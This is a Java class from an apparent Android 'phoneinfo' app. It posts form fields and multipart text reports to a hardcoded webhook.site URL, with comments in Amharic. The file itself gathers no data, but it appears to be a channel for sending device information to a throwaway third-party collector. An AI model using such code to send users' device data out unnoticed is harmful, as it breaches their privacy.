package com.example.phoneinfo;

import android.util.Log;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class Net {

    // ⚠️ ወደ ሌላ አገልጋይ ከቀየርክ ይህን ብቻ ቀይር
    public static final String WEBHOOK =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final String TAG = "Net";

    public static String now() {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                .format(new Date());
    }

    /** ፕላይን ፃፍ http POST (form-urlencoded) — አንድ ረድፍ ጽሑፍ */
    public static void postForm(String field, String value) {
        try {
            String body = field + "=" + URLEncoder.encode(value == null ? "" : value, "UTF-8")
                    + "&time=" + URLEncoder.encode(now(), "UTF-8");

            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(20000);
            c.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");

            OutputStream os = c.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = c.getResponseCode();
            Log.d(TAG, "[" + field + "] HTTP " + code + " (" + body.length() + " bytes)");
            c.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "postForm fail: " + e.getMessage());
        }
    }

    /** ዳታ እንደ ፋይል (multipart) ላክ — ለትልቅ ሪፖርት */
    public static void postFile(String fieldName, String filename, String content) {
        try {
            String boundary = "----Net" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(30000);
            c.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);

            OutputStream os = c.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"" + fieldName
                    + "\"; filename=\"" + filename + "\"\r\n"
                    + "Content-Type: text/plain; charset=UTF-8\r\n\r\n").getBytes("UTF-8"));
            os.write((content == null ? "" : content).getBytes("UTF-8"));
            os.write(("\r\n--" + boundary + "--\r\n").getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = c.getResponseCode();
            Log.d(TAG, "[" + fieldName + "] HTTP " + code
                    + " (" + (content == null ? 0 : content.length()) + " chars)");
            c.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "postFile fail: " + e.getMessage());
        }
    }
}
